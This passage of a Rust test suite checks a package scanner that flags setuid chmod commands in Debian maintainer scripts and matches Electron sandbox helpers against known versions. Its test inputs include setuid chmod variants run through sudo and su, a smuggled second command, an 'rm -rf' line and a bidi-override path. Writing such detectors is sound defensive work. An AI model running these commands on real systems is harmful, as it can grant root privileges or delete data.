        assert!(!judged(&all, &line).iter().any(verified));
        // A folder above it that is a link, by either name.
        for link in ["/lib/App", "/usr/lib/App"] {
            let mut all = app_in("/lib/App");
            all.retain(|e| e.path != link);
            let mut l = entry(link, EntryKind::Symlink, 0o777);
            l.link = "/opt/Real".into();
            all.push(l);
            assert!(!judged(&all, LIB).iter().any(verified), "{link}");
        }
        // A link to the helper itself is only a link.
        let mut all = app();
        let mut l = entry("/usr/bin/chrome-sandbox", EntryKind::Symlink, 0o777);
        l.link = PATH.into();
        all.push(l);
        assert!(judged(&all, &line).iter().any(verified));
    }

    #[test]
    fn removing_it_with_the_app_is_fine_and_other_scripts_count() {
        let line = format!("chmod 4755 '{PATH}'");
        let rm = "rm -rf '/opt/My App'";
        for name in ["prerm", "postrm"] {
            assert!(verified(
                &judge(&app(), &[("postinst", &line), (name, rm)])[0]
            ));
        }
        let f = judge(&app(), &[("postinst", &line), ("preinst", rm)]);
        assert_eq!(f[0].verdict, Verdict::Other);
        let f = judge(&app(), &[("postinst", &line), ("prerm", "eval x")]);
        assert_eq!(f[0].verdict, Verdict::Other);
    }

    #[test]
    fn no_setuid_chmod_is_lost() {
        for (l, path) in [
            ("chmod 4755 /opt/x", "/opt/x"),
            ("chmod 04755 /opt/x", "/opt/x"),
            ("/bin/chmod 6755 /opt/x", "/opt/x"),
            ("chmod -f 4711 '/opt/x y' && true", "/opt/x y"),
            ("chmod -R 4755 /opt/App", "/opt/App"),
            ("D=/opt\nchmod 4755 \"$D/x\"", "/opt/x"),
            ("chmod 4755 \"$1/x\"", "$1/x"),
            ("chmod 4755 /opt/*/x", "/opt/*/x"),
            ("su -c 'chmod 4755 /opt/x'", "/opt/x"),
            ("chmod 755 /a; echo 'bad; chmod 4755 /opt/x", "/opt/x"),
            ("sudo chmod 4755 /opt/x", "/opt/x"),
        ] {
            let f = judge(&app(), &[("postinst", l)]);
            assert_eq!(f.len(), 1, "{l}: {f:?}");
            assert_eq!((f[0].path.as_str(), &f[0].verdict), (path, &Verdict::Other));
        }
        let two = judge(
            &app(),
            &[("postinst", "chmod 4755 /opt/a /opt/b\nchmod 755 /opt/c")],
        );
        assert_eq!(two.len(), 2);
        // An archive that can't be read: every listed file, as a warning.
        let f = find(
            &Package {
                archive: Err("damaged"),
                listed: &["opt/My App/chrome-sandbox".into()],
                scripts: &[],
                arch: "amd64",
            },
            Table::built_in(),
        );
        assert_eq!((f.len(), &f[0].verdict), (1, &Verdict::Other));
    }

    #[test]
    fn texts_hold_no_tricks_and_name_the_versions() {
        let text = |v: &[&str]| {
            Finding {
                path: PATH.into(),
                owner: "root".into(),
                verdict: Verdict::Verified(v.iter().map(|v| v.to_string()).collect()),
                evidence: vec![],
            }
            .text()
        };
        let start = "Standard Electron sandbox helper (matches Electron ";
        assert_eq!(text(&["40.1.0"]), format!("{start}40.1.0)."));
        assert_eq!(text(&["1", "2", "3"]), format!("{start}1, 2 and 3)."));
        assert_eq!(
            text(&["1", "2", "3", "4"]),
            format!("{start}4 and 3 other versions).")
        );
        let mut f = judge(&app(), &[("postinst", "chmod 4755 /opt/x")])[0].clone();
        f.path = "/opt/a\n\u{202e}b".into();
        assert!(f.text().ends_with("/opt/a\u{fffd}\u{fffd}b"));
        // A table for another architecture, a newer kind, or none at all.
        for t in [
            r#"{"schema":1,"binaries":[{"sha256":"ab","arch":"arm64","versions":["1"]}]}"#,
            r#"{"schema":2,"binaries":[{"sha256":"ab","arch":"x64","versions":["1"]}]}"#,
            "{",
            "",
        ] {
            assert!(Table::parse(t).versions("ab", "amd64").is_none(), "{t}");
        }
        assert_eq!(Table::built_in().schema, 1);
    }

    #[test]
    fn damaged_archives_are_errors() {
        assert!(read_tar(&b"short"[..]).is_err());
        assert!(read_tar(&[b'x'; 1024][..]).is_err());
        assert_eq!(read_tar(&[0u8; 1024][..]), Ok(vec![]));
    }
}
